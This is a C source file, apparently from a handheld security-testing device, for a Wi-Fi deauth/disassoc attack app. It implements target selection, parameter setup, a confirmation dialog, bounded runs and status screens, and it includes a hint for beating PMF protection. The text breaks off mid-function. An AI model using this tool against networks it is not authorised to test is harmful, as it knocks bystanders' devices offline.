/*
 * app_wifi_attack.c — Wi-Fi Deauth/Dissoc (TASKS.md AKN-0006, ADR-0057,
 * SECURITY_SCOPE §3.1/§8). Flow: pick a target from the survey AP list
 * (AP, optionally AP + client) or a channel-wide broadcast, choose mode
 * (deauth/disassoc), reason code, interval and bounded duration, then an
 * explicit confirmation that names the target BSSID/client MAC and the
 * parameters before anything is transmitted. While running it shows frames
 * sent, elapsed/remaining time, channel and the honest active mode; BACK or
 * OK stops immediately (reason user) and closes the radio. The radio is
 * never left open and the tick source never runs outside a confirmed run;
 * leaving the app stops everything in on_stop.
 *
 * Identifiers (BSSID, client MAC, SSID) are drawn on the screen only; console
 * logs carry counts, channel/reason/interval numbers and state labels
 * (SECURITY_SCOPE §2).
 */
#include <stdio.h>
#include <string.h>

#include "akn_app.h"
#include "akn_buzzer.h"
#include "akn_diag.h"
#include "akn_event.h"
#include "akn_hal.h"
#include "akn_input.h"
#include "akn_log.h"
#include "akn_theme.h"
#include "akn_ui.h"
#include "akn_wifi.h"
#include "akn_wifi_attack_port.h"
#include "attack_tick.h"
#include "deauth_ctrl.h"
#include "gfx_font.h"
#include "survey.h"
#include "ui_dialog.h"

#define PMF_WARNING "WPA3/802.11w PMF blocks deauth"
#define PMF_HINT1 "for phones pick AP + client,"
#define PMF_HINT2 "not broadcast"
#define TX_FAIL_HINT "(radio mode/policy)"
#define TARGET_ROW_H 30

typedef enum {
    MODE_TARGET = 0,
    MODE_SETUP,
    MODE_RUNNING,
    MODE_STOPPED,
} app_mode_t;

typedef enum {
    ROW_TARGET = 0,
    ROW_CLIENT,
    ROW_CHANNEL,
    ROW_MODE,
    ROW_REASON,
    ROW_INTERVAL,
    ROW_DURATION,
    ROW_START,
    ROW_COUNT
} setup_row_t;

typedef struct {
    bool broadcast;
    uint8_t bssid[6];
    uint8_t ssid[WIFI_AP_SSID_MAX];
    uint8_t ssid_len;
    uint8_t channel;
    uint8_t client_count;
    uint8_t clients[WIFI_AP_CLIENTS_MAX][6];
    bool sec_valid;
    bool pmf_required;
    bool pmf_capable;
} attack_target_t;

static const uint8_t k_reasons[] = {1u, 2u, 3u, 4u, 5u, 6u, 7u, 8u, 15u};
static const uint16_t k_intervals_ms[] = {100u, 250u, 500u, 1000u};
static const uint16_t k_durations_s[] = {5u, 10u, 30u, 60u};
#define REASON_DEFAULT 6u /* reason code 7 */
#define INTERVAL_DEFAULT 1u /* 250 ms */
#define DURATION_DEFAULT 0u /* 5 s */

static akn_screen_t s_screen;
static app_mode_t s_mode;
static bool s_wifi_started;
static bool s_running;

/* Survey snapshot and the bounded target list (PSRAM, linker.lf). */
static wifi_survey_t s_survey;
static attack_target_t s_targets[WIFI_SURVEY_MAX_AP + 1u];

static size_t s_target_count;
static size_t s_target_sel;
static size_t s_target_top;
static uint8_t s_broadcast_channel = 6u;

/* Setup state. */
static attack_target_t s_target;
static size_t s_target_ap_number;
static size_t s_setup_row;
static size_t s_client_sel; /* 0 = broadcast, 1.. = target.clients[sel-1] */
static size_t s_mode_sel;   /* 0 deauth, 1 disassoc */
static size_t s_reason_sel;
static size_t s_interval_sel;
static size_t s_duration_sel;
static uint8_t s_channel;

static deauth_cfg_t s_pending_cfg;
static deauth_ctrl_t s_ctrl;
static uint32_t s_tx_ok;
static uint32_t s_tx_err;
static bool s_tx_warn;
static char s_tx_warn_line[40];
static char s_val[24];

/* ---- helpers ----------------------------------------------------------------------------- */

static void alert(const char *title, const char *text)
{
    (void)akn_ui_dialog_alert(title, text, NULL, NULL);
}

static void alert_error(const char *title, const char *what, akn_err_t err)
{
    char msg[64];
    (void)snprintf(msg, sizeof msg, "%s: %s", what, akn_err_str(err));
    alert(title, msg);
}

static void refresh_tx_stats(void)
{
    akn_wifi_attack_port_stats_t st;
    akn_wifi_attack_port_stats(&st);
    s_tx_ok = st.tx_ok;
    s_tx_err = st.tx_err;
}

static void note_tx_failure(akn_err_t err)
{
    if (s_tx_warn) {
        return;
    }
    s_tx_warn = true;
    (void)snprintf(s_tx_warn_line, sizeof s_tx_warn_line, "TX failing: %s", akn_err_str(err));
    AKN_LOGW("deauth", "TX failing: %s (radio mode/policy)", akn_err_str(err));
}

static void invalidate_all(void)
{
    akn_ui_invalidate(&s_screen, akn_ui_content_rect());
}

static void fit_ascii(char *text, int16_t cols)
{
    if (cols < 0 || strlen(text) <= (size_t)cols) {
        return;
    }
    text[cols] = '\0';
}

static void mac_text(const uint8_t mac[6], char *out, size_t n)
{
    (void)snprintf(out, n, "%02x:%02x:%02x:%02x:%02x:%02x", mac[0], mac[1], mac[2], mac[3],
                   mac[4], mac[5]);
}

static void tenths_text(uint32_t ms, char *out, size_t n)
{
    (void)snprintf(out, n, "%lu.%lu", (unsigned long)(ms / 1000u),
                   (unsigned long)((ms % 1000u) / 100u));
}

static const char *mode_label(void)
{
    return s_mode_sel == 0u ? "deauth" : "disassoc";
}

static const char *target_label(void)
{
    if (s_target.broadcast) {
        return "broadcast";
    }
    (void)snprintf(s_val, sizeof s_val, "AP %u", (unsigned)s_target_ap_number);
    return s_val;
}

static const char *client_label(void)
{
    if (s_target.broadcast || s_client_sel == 0u) {
        return "broadcast";
    }
    (void)snprintf(s_val, sizeof s_val, "client %u", (unsigned)s_client_sel);
    return s_val;
}

static const char *pmf_label(const attack_target_t *t)
{
    if (!t->sec_valid) {
        return "unknown";
    }
    if (t->pmf_required) {
        return "required";
    }
    if (t->pmf_capable) {
        return "capable";
    }
    return "absent";
}

static void ssid_text(const attack_target_t *t, char *out, size_t n)
{
    if (t->ssid_len == 0u) {
        (void)snprintf(out, n, "(hidden)");
        return;
    }
    size_t o = 0;
    for (uint8_t i = 0; i < t->ssid_len && o + 1u < n; i++) {
        uint8_t c = t->ssid[i];
        out[o++] = (c >= 0x20u && c <= 0x7Eu) ? (char)c : '.';
    }
    out[o] = '\0';
}

/* ---- target list ------------------------------------------------------------------------- */

static void targets_refresh(void)
{
    akn_wifi_survey_copy(&s_survey);
    size_t count = 0u;
    size_t n = survey_ap_count(&s_survey);
    for (size_t i = 0; i < n && count < WIFI_SURVEY_MAX_AP; i++) {
        const wifi_ap_t *ap = survey_ap_at(&s_survey, i);
        if (ap == NULL || ap->channel < 1u || ap->channel > 14u) {
            continue;
        }
        attack_target_t *t = &s_targets[count++];
        memset(t, 0, sizeof(*t));
        t->broadcast = false;
        memcpy(t->bssid, ap->bssid, 6u);
        uint8_t slen = ap->ssid_len <= WIFI_AP_SSID_MAX ? ap->ssid_len : (uint8_t)WIFI_AP_SSID_MAX;
        memcpy(t->ssid, ap->ssid, slen);
        t->ssid_len = slen;
        t->channel = ap->channel;
        t->client_count = ap->client_count <= WIFI_AP_CLIENTS_MAX ? ap->client_count
                                                                  : (uint8_t)WIFI_AP_CLIENTS_MAX;
        memcpy(t->clients, ap->clients, (size_t)t->client_count * 6u);
        t->sec_valid = ap->sec_valid;
        t->pmf_required = ap->sec_valid && ap->sec.pmf_required;
        t->pmf_capable = ap->sec_valid && ap->sec.pmf_capable;
    }
    /* The channel-wide broadcast entry is always last. */
    if (count < WIFI_SURVEY_MAX_AP + 1u) {
        attack_target_t *b = &s_targets[count++];
        memset(b, 0, sizeof(*b));
        b->broadcast = true;
        memset(b->bssid, 0xFFu, 6u);
        b->channel = s_broadcast_channel >= 1u && s_broadcast_channel <= 14u ? s_broadcast_channel
                                                                             : 6u;
    }
    s_target_count = count;
    if (s_target_sel >= s_target_count) {
        s_target_sel = s_target_count - 1u;
    }
    s_target_top = 0u;
}

static size_t target_rows_visible(void)
{
    gfx_rect_t c = akn_ui_content_rect();
    int16_t avail = (int16_t)(c.h - 16 - 14);
    if (avail < TARGET_ROW_H) {
        return 1u;
    }
    return (size_t)(avail / TARGET_ROW_H);
}

static int16_t target_cols(bool overflow)
{
    gfx_rect_t c = akn_ui_content_rect();
    int16_t w = (int16_t)(c.w - 2 * AKN_THEME_TEXT_X - (overflow ? AKN_THEME_SCROLLBAR_W : 0));
    return (int16_t)(w / gfx_font_mono10.w);
}

static void target_select(size_t want)
{
    if (s_target_count == 0u) {
        return;
    }
    if (want >= s_target_count) {
        want = s_target_count - 1u;
    }
    s_target_sel = want;
    size_t rows = target_rows_visible();
    if (s_target_sel < s_target_top) {
        s_target_top = s_target_sel;
    } else if (s_target_sel >= s_target_top + rows) {
        s_target_top = s_target_sel + 1u - rows;
    }
    invalidate_all();
    AKN_LOGI("deauth", "select target %u", (unsigned)s_target_sel);
    akn_buzzer_click();
}

static void target_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, (int16_t)(c.y + 4), "Select target",
                   AKN_THEME_ACCENT, AKN_THEME_BG, true);

    bool overflow = s_target_count > target_rows_visible();
    int16_t cols = target_cols(overflow);
    size_t rows = target_rows_visible();
    for (size_t i = 0; i < rows && s_target_top + i < s_target_count; i++) {
        size_t idx = s_target_top + i;
        const attack_target_t *t = &s_targets[idx];
        bool selected = idx == s_target_sel;
        uint16_t bg = selected ? AKN_THEME_SEL_BG : AKN_THEME_BG;
        uint16_t fg = selected ? AKN_THEME_SEL_FG : AKN_THEME_FG;
        int16_t y = (int16_t)(c.y + 16 + (int16_t)i * TARGET_ROW_H);
        if (selected) {
            gfx_fill(s, (gfx_rect_t){c.x, y, (int16_t)(c.w - (overflow ? AKN_THEME_SCROLLBAR_W : 0)),
                                     TARGET_ROW_H},
                     bg);
        }
        int16_t tx = (int16_t)(c.x + AKN_THEME_TEXT_X);
        char ssid[WIFI_AP_SSID_MAX + 1u];
        char line[96];
        if (t->broadcast) {
            (void)snprintf(line, sizeof line, "Broadcast ch=%u", (unsigned)t->channel);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, y, line, fg, bg, true);
            (void)snprintf(line, sizeof line, "all clients on channel");
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 10), line, fg, bg, true);
            (void)snprintf(line, sizeof line, "LEFT/RIGHT changes ch");
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 20), line, fg, bg, true);
        } else {
            ssid_text(t, ssid, sizeof ssid);
            (void)snprintf(line, sizeof line, "AP %u %s ch=%u", (unsigned)(idx + 1u), ssid,
                           (unsigned)t->channel);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, y, line, fg, bg, true);
            char mac[20];
            mac_text(t->bssid, mac, sizeof mac);
            (void)snprintf(line, sizeof line, "%s pmf=%s", mac, pmf_label(t));
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 10), line, fg, bg, true);
            (void)snprintf(line, sizeof line, "clients=%u", (unsigned)t->client_count);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 20), line, fg, bg, true);
        }
    }
    if (overflow) {
        gfx_rect_t track = {(int16_t)(c.x + c.w - AKN_THEME_SCROLLBAR_W), c.y, AKN_THEME_SCROLLBAR_W,
                            c.h};
        gfx_fill(s, track, AKN_THEME_SCROLL_BAR);
        int32_t thumb_h = (int32_t)c.h * (int32_t)rows / (int32_t)s_target_count;
        int32_t thumb_y = (int32_t)c.h * (int32_t)s_target_top / (int32_t)s_target_count;
        gfx_fill(s,
                 (gfx_rect_t){track.x, (int16_t)(c.y + thumb_y), AKN_THEME_SCROLLBAR_W,
                              (int16_t)(thumb_h < 4 ? 4 : thumb_h)},
                 AKN_THEME_SCROLL_THUMB);
    }
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X,
                   (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), PMF_WARNING, AKN_THEME_FG,
                   AKN_THEME_BG, true);
}

/* ---- setup ------------------------------------------------------------------------------- */

static const char *setup_value(size_t row)
{
    switch (row) {
        case ROW_TARGET:
            return target_label();
        case ROW_CLIENT:
            return client_label();
        case ROW_CHANNEL:
            (void)snprintf(s_val, sizeof s_val, "%u", (unsigned)s_channel);
            return s_val;
        case ROW_MODE:
            return mode_label();
        case ROW_REASON:
            (void)snprintf(s_val, sizeof s_val, "%u", (unsigned)k_reasons[s_reason_sel]);
            return s_val;
        case ROW_INTERVAL:
            (void)snprintf(s_val, sizeof s_val, "%ums", (unsigned)k_intervals_ms[s_interval_sel]);
            return s_val;
        case ROW_DURATION:
            (void)snprintf(s_val, sizeof s_val, "%us", (unsigned)k_durations_s[s_duration_sel]);
            return s_val;
        case ROW_START:
            return "OK";
        case ROW_COUNT:
            break;
    }
    return "";
}

static void setup_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    static const char *const k_labels[ROW_COUNT] = {"Target",   "Client",  "Channel", "Mode",
                                                    "Reason",   "Interval", "Duration",
                                                    "Start attack"};
    int16_t w = c.w;
    for (size_t i = 0; i < ROW_COUNT; i++) {
        bool selected = i == s_setup_row;
        uint16_t bg = selected ? AKN_THEME_SEL_BG : AKN_THEME_BG;
        uint16_t fg = selected ? AKN_THEME_SEL_FG : AKN_THEME_FG;
        int16_t y = (int16_t)(AKN_THEME_STATUSBAR_H + (int16_t)i * AKN_THEME_ROW_H);
        if (selected) {
            gfx_fill(s, (gfx_rect_t){0, y, w, AKN_THEME_ROW_H}, bg);
        }
        int16_t ty = (int16_t)(y + AKN_THEME_ROW_TEXT_Y);
        (void)gfx_text(s, &gfx_font_mono16, AKN_THEME_TEXT_X, ty, k_labels[i], fg, bg, true);
        const char *value = setup_value(i);
        int16_t vx = (int16_t)(w - AKN_THEME_TEXT_X - gfx_text_width(&gfx_font_mono16, value));
        (void)gfx_text(s, &gfx_font_mono16, vx, ty, value, fg, bg, true);
    }
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X,
                   (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), PMF_WARNING, AKN_THEME_FG,
                   AKN_THEME_BG, true);
}

static bool row_adjust(size_t row, int dir)
{
    switch (row) {
        case ROW_CLIENT: {
            if (s_target.broadcast || s_target.client_count == 0u) {
                return false;
            }
            size_t n = (size_t)s_target.client_count + 1u;
            if (dir > 0) {
                s_client_sel = (s_client_sel + 1u) % n;
            } else {
                s_client_sel = (s_client_sel + n - 1u) % n;
            }
            AKN_LOGI("deauth", "client %u", (unsigned)s_client_sel);
            return true;
        }
        case ROW_CHANNEL:
            if (!s_target.broadcast) {
                return false;
            }
            if (dir > 0) {
                s_broadcast_channel = (uint8_t)(s_broadcast_channel % 14u + 1u);
            } else {
                s_broadcast_channel = (uint8_t)((s_broadcast_channel + 12u) % 14u + 1u);
            }
            s_channel = s_broadcast_channel;
            AKN_LOGI("deauth", "channel %u", (unsigned)s_channel);
            return true;
        case ROW_MODE:
            s_mode_sel = s_mode_sel == 0u ? 1u : 0u;
            AKN_LOGI("deauth", "mode %s", mode_label());
            return true;
        case ROW_REASON: {
            size_t n = sizeof k_reasons / sizeof k_reasons[0];
            s_reason_sel = dir > 0 ? (s_reason_sel + 1u) % n : (s_reason_sel + n - 1u) % n;
            AKN_LOGI("deauth", "reason %u", (unsigned)k_reasons[s_reason_sel]);
            return true;
        }
        case ROW_INTERVAL: {
            size_t n = sizeof k_intervals_ms / sizeof k_intervals_ms[0];
            s_interval_sel = dir > 0 ? (s_interval_sel + 1u) % n : (s_interval_sel + n - 1u) % n;
            AKN_LOGI("deauth", "interval %u", (unsigned)k_intervals_ms[s_interval_sel]);
            return true;
        }
        case ROW_DURATION: {
            size_t n = sizeof k_durations_s / sizeof k_durations_s[0];
            s_duration_sel = dir > 0 ? (s_duration_sel + 1u) % n : (s_duration_sel + n - 1u) % n;
            AKN_LOGI("deauth", "duration %u", (unsigned)k_durations_s[s_duration_sel]);
            return true;
        }
        case ROW_TARGET:
        case ROW_START:
        case ROW_COUNT:
            return false;
    }
    return false;
}

/* Build the configuration the setup screen currently shows. */
static void build_cfg(deauth_cfg_t *cfg)
{
    memset(cfg, 0, sizeof(*cfg));
    cfg->kind = s_mode_sel == 0u ? DEAUTH_KIND_DEAUTH : DEAUTH_KIND_DISASSOC;
    memcpy(cfg->bssid.a, s_target.bssid, 6u);
    cfg->broadcast = s_target.broadcast || s_client_sel == 0u;
    if (!cfg->broadcast && s_client_sel <= s_target.client_count) {
        memcpy(cfg->client.a, s_target.clients[s_client_sel - 1u], 6u);
    }
    cfg->channel = s_channel;
    cfg->reason_code = k_reasons[s_reason_sel];
    cfg->interval_ms = k_intervals_ms[s_interval_sel];
    cfg->duration_ms = (uint32_t)k_durations_s[s_duration_sel] * 1000u;
}

/* ---- run control ------------------------------------------------------------------------- */

static akn_err_t app_tx(void *ctx, const uint8_t *frame, size_t len)
{
    (void)ctx;
    return akn_wifi_attack_tx(frame, len);
}

static void finish_run(void)
{
    refresh_tx_stats();
    attack_tick_stop();
    akn_wifi_attack_close();
    s_running = false;
    s_mode = MODE_STOPPED;
    AKN_LOGI("deauth", "stop reason=%s sent=%lu elapsed=%lu remaining=%lu",
             deauth_stop_reason_str(s_ctrl.stop_reason), (unsigned long)s_ctrl.frames_sent,
             (unsigned long)s_ctrl.elapsed_ms, (unsigned long)s_ctrl.remaining_ms);
    invalidate_all();
}

static void stop_user(void)
{
    if (!s_running) {
        return;
    }
    (void)deauth_ctrl_stop_user(&s_ctrl, akn_hal_now_us());
    finish_run();
}

static void start_confirmed(akn_dialog_result_t result, void *ctx)
{
    (void)ctx;
    if (result != AKN_DIALOG_OK) {
        AKN_LOGI("deauth", "start cancelled");
        return;
    }
    /* The survey radio must be closed before the attack opens the radio. */
    if (s_wifi_started) {
        akn_wifi_stop();
        s_wifi_started = false;
    }
    s_tx_ok = 0u;
    s_tx_err = 0u;
    s_tx_warn = false;
    s_tx_warn_line[0] = '\0';
    akn_err_t err = akn_wifi_attack_open(s_pending_cfg.channel);
    if (err != AKN_OK) {
        AKN_LOGW("deauth", "radio open failed: %s", akn_err_str(err));
        alert_error("Radio error", "radio error", err);
        return;
    }
    refresh_tx_stats();
    deauth_ctrl_init(&s_ctrl);
    err = deauth_ctrl_confirm(&s_ctrl, &s_pending_cfg);
    if (err != AKN_OK) {
        akn_wifi_attack_close();
        AKN_LOGW("deauth", "setup refused: %s", akn_err_str(err));
        alert_error("Invalid setup", "setup error", err);
        return;
    }
    err = deauth_ctrl_start(&s_ctrl, akn_hal_now_us());
    if (err != AKN_OK) {
        akn_wifi_attack_close();
        AKN_LOGW("deauth", "start failed: %s", akn_err_str(err));
        alert_error("Start error", "start error", err);
        return;
    }
    err = attack_tick_start();
    if (err != AKN_OK) {
        (void)deauth_ctrl_stop_user(&s_ctrl, akn_hal_now_us());
        akn_wifi_attack_close();
        AKN_LOGW("deauth", "timer failed: %s", akn_err_str(err));
        alert_error("Timer error", "timer error", err);
        return;
    }
    s_running = true;
    s_mode = MODE_RUNNING;
    AKN_LOGI("deauth", "start mode=%s target=%s ch=%u reason=%u interval=%u duration=%u",
             deauth_kind_str(s_pending_cfg.kind),
             s_pending_cfg.broadcast ? "broadcast" : "client", (unsigned)s_pending_cfg.channel,
             (unsigned)s_pending_cfg.reason_code, (unsigned)s_pending_cfg.interval_ms,
             (unsigned)s_pending_cfg.duration_ms);
    invalidate_all();
}

static void ask_start(void)
{
    deauth_cfg_t cfg;
    build_cfg(&cfg);
    deauth_ctrl_t tmp;
    deauth_ctrl_init(&tmp);
    akn_err_t err = deauth_ctrl_confirm(&tmp, &cfg);
    if (err != AKN_OK) {
        AKN_LOGW("deauth", "confirm refused: %s", akn_err_str(err));
        alert("Invalid setup", "Check the target and parameters.");
        return;
    }
    s_pending_cfg = cfg;

    char title[32];
    (void)snprintf(title, sizeof title, "Start %s?", deauth_kind_str(cfg.kind));
    char msg[160];
    uint32_t duration_s = cfg.duration_ms / 1000u;
    char bssid[20];
    char client[20];
    if (s_target.broadcast) {
        (void)snprintf(msg, sizeof msg,
                       "Target broadcast ch=%u\nClient broadcast\n%s r%u %ums %us\n%s",
                       (unsigned)cfg.channel, deauth_kind_str(cfg.kind),
                       (unsigned)cfg.reason_code, (unsigned)cfg.interval_ms,
                       (unsigned)duration_s, PMF_WARNING);
    } else {
        mac_text(cfg.bssid.a, bssid, sizeof bssid);
        if (cfg.broadcast) {
            (void)snprintf(msg, sizeof msg,
                           "BSSID %s\nClient broadcast\n%s r%u %ums %us\n%s", bssid,
                           deauth_kind_str(cfg.kind), (unsigned)cfg.reason_code,
                           (unsigned)cfg.interval_ms, (unsigned)duration_s, PMF_WARNING);
        } else {
            mac_text(cfg.client.a, client, sizeof client);
            (void)snprintf(msg, sizeof msg,
                           "BSSID %s\nClient %s\n%s r%u %ums %us\n%s", bssid, client,
                           deauth_kind_str(cfg.kind), (unsigned)cfg.reason_code,
                           (unsigned)cfg.interval_ms, (unsigned)duration_s, PMF_WARNING);
        }
    }
    AKN_LOGI("deauth", "confirm mode=%s target=%s ch=%u reason=%u interval=%u duration=%u",
             deauth_kind_str(cfg.kind), cfg.broadcast ? "broadcast" : "client",
             (unsigned)cfg.channel, (unsigned)cfg.reason_code, (unsigned)cfg.interval_ms,
             (unsigned)cfg.duration_ms);
    (void)akn_ui_dialog_confirm(title, msg, start_confirmed, NULL);
}

static void choose_target(void)
{
    if (s_target_sel >= s_target_count) {
        return;
    }
    s_target = s_targets[s_target_sel];
    s_target_ap_number = s_target.broadcast ? 0u : s_target_sel + 1u;
    s_client_sel = 0u;
    s_channel = s_target.channel;
    s_mode_sel = 0u;
    s_reason_sel = REASON_DEFAULT;
    s_interval_sel = INTERVAL_DEFAULT;
    s_duration_sel = DURATION_DEFAULT;
    s_setup_row = 0u;
    s_mode = MODE_SETUP;
    AKN_LOGI("deauth", "target %s ch=%u clients=%u", s_target.broadcast ? "broadcast" : "ap",
             (unsigned)s_channel, (unsigned)s_target.client_count);
    invalidate_all();
}

static void step_attack(void)
{
    akn_err_t err = deauth_ctrl_tick(&s_ctrl, akn_hal_now_us(), app_tx, NULL);
    refresh_tx_stats();
    if (s_ctrl.state == DEAUTH_STATE_STOPPED) {
        if (err != AKN_OK) {
            AKN_LOGW("deauth", "tx failed: %s", akn_err_str(err));
            if (s_ctrl.tx_errors > 0u) {
                note_tx_failure(err);
            }
        }
        finish_run();
        return;
    }
    if (err != AKN_OK) {
        AKN_LOGW("deauth", "tick failed: %s", akn_err_str(err));
        if (s_ctrl.tx_errors > 0u) {
            note_tx_failure(err);
        }
    }
    invalidate_all();
}

/* ---- running / stopped screens ----------------------------------------------------------- */

static void draw_run_line(gfx_surface_t *s, int16_t x, int16_t y, int16_t cols, const char *text,
                          uint16_t fg)
{
    char line[96];
    (void)snprintf(line, sizeof line, "%s", text);
    fit_ascii(line, cols);
    (void)gfx_text(s, &gfx_font_mono10, x, y, line, fg, AKN_THEME_BG, true);
}

static void draw_pmf_footer(gfx_surface_t *s, gfx_rect_t c, bool hint)
{
    int16_t y2 = (int16_t)(c.y + c.h - gfx_font_mono10.h - 2);
    if (hint) {
        int16_t y1 = (int16_t)(y2 - 12);
        int16_t y0 = (int16_t)(y1 - 12);
        (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, y0, PMF_HINT1, AKN_THEME_FG,
                       AKN_THEME_BG, true);
        (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, y1, PMF_HINT2, AKN_THEME_FG,
                       AKN_THEME_BG, true);
    }
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, y2, PMF_WARNING, AKN_THEME_FG,
                   AKN_THEME_BG, true);
}

static void running_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    int16_t x = (int16_t)(c.x + AKN_THEME_TEXT_X);
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    int16_t y = (int16_t)(c.y + 4);
    char line[96];
    char bssid[20];
    char client[20];
    char el[16];
    char rem[16];

    (void)snprintf(line, sizeof line, "MODE %s",
                   s_pending_cfg.kind == DEAUTH_KIND_DEAUTH ? "DEAUTH" : "DISASSOC");
    draw_run_line(s, x, y, cols, line, AKN_THEME_ACCENT);
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "TARGET %s ch=%u",
                   s_pending_cfg.broadcast ? "BROADCAST" : "CLIENT",
                   (unsigned)s_pending_cfg.channel);
    draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    y = (int16_t)(y + 12);
    if (s_target.broadcast) {
        draw_run_line(s, x, y, cols, "BSSID broadcast", AKN_THEME_FG);
    } else {
        mac_text(s_pending_cfg.bssid.a, bssid, sizeof bssid);
        (void)snprintf(line, sizeof line, "BSSID %s", bssid);
        draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    }
    y = (int16_t)(y + 12);
    if (s_pending_cfg.broadcast) {
        draw_run_line(s, x, y, cols, "CLIENT broadcast", AKN_THEME_FG);
    } else {
        mac_text(s_pending_cfg.client.a, client, sizeof client);
        (void)snprintf(line, sizeof line, "CLIENT %s", client);
        draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    }
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "ch=%u reason=%u interval=%ums",
                   (unsigned)s_pending_cfg.channel, (unsigned)s_pending_cfg.reason_code,
                   (unsigned)s_pending_cfg.interval_ms);
    draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    y = (int16_t)(y + 12);
    tenths_text(s_ctrl.elapsed_ms, el, sizeof el);
    tenths_text(s_ctrl.remaining_ms, rem, sizeof rem);
    (void)snprintf(line, sizeof line, "sent %lu elapsed=%ss rem=%ss",
                   (unsigned long)s_ctrl.frames_sent, el, rem);
    draw_run_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "TX ok: %lu  err: %lu", (unsigned long)s_tx_ok,
                   (unsigned long)s_tx_err);
    draw_run_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
    y = (int16_t)(y + 12);
    if (s_tx_warn) {
        draw_run_line(s, x, y, cols, s_tx_warn_line, AKN_THEME_ERROR);
        y = (int16_t)(y + 12);
        draw_run_line(s, x, y, cols, TX_FAIL_HINT, AKN_THEME_ERROR);
        y = (int16_t)(y + 12);
    }
    draw_run_line(s, x, y, cols, "BACK stops now", AKN_THEME_FG);

    draw_pmf_footer(s, c, true);
}

static void stopped_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    int16_t x = (int16_t)(c.x + AKN_THEME_TEXT_X);
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    int16_t y = (int16_t)(c.y + 4);
    char line[96];
    char bssid[20];
    char client[20];
    char el[16];
    char rem[16];

    (void)snprintf(line, sizeof line, "MODE %s",
                   s_pending_cfg.kind == DEAUTH_KIND_DEAUTH ? "DEAUTH" : "DISASSOC");
    draw_run_line(s, x, y, cols, line, AKN_THEME_ACCENT);
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "STOPPED: %s",
                   deauth_stop_reason_str(s_ctrl.stop_reason));
    draw_run_line(s, x, y, cols, line,
                  s_ctrl.stop_reason == DEAUTH_STOP_ERROR ? AKN_THEME_ERROR : AKN_THEME_FG);
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "TARGET %s ch=%u",
                   s_pending_cfg.broadcast ? "BROADCAST" : "CLIENT",
                   (unsigned)s_pending_cfg.channel);
    draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    y = (int16_t)(y + 12);
    if (s_target.broadcast) {
        draw_run_line(s, x, y, cols, "BSSID broadcast", AKN_THEME_FG);
    } else {
        mac_text(s_pending_cfg.bssid.a, bssid, sizeof bssid);
        (void)snprintf(line, sizeof line, "BSSID %s", bssid);
        draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    }
    y = (int16_t)(y + 12);
    if (s_pending_cfg.broadcast) {
        draw_run_line(s, x, y, cols, "CLIENT broadcast", AKN_THEME_FG);
    } else {
        mac_text(s_pending_cfg.client.a, client, sizeof client);
        (void)snprintf(line, sizeof line, "CLIENT %s", client);
        draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    }
    y = (int16_t)(y + 12);
    tenths_text(s_ctrl.elapsed_ms, el, sizeof el);
    tenths_text(s_ctrl.remaining_ms, rem, sizeof rem);
    (void)snprintf(line, sizeof line, "sent %lu elapsed=%ss rem=%ss",
                   (unsigned long)s_ctrl.frames_sent, el, rem);
    draw_run_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "TX ok: %lu  err: %lu", (unsigned long)s_tx_ok,
                   (unsigned long)s_tx_err);
    draw_run_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
    y = (int16_t)(y + 12);
    (void)snprintf(line, sizeof line, "reason=%u interval=%ums",
                   (unsigned)s_pending_cfg.reason_code, (unsigned)s_pending_cfg.interval_ms);
    draw_run_line(s, x, y, cols, line, AKN_THEME_FG);
    y = (int16_t)(y + 12);
    draw_run_line(s, x, y, cols, "OK/BACK: setup", AKN_THEME_FG);
    y = (int16_t)(y + 12);
    if (s_tx_warn) {
        draw_run_line(s, x, y, cols, s_tx_warn_line, AKN_THEME_ERROR);
        y = (int16_t)(y + 12);
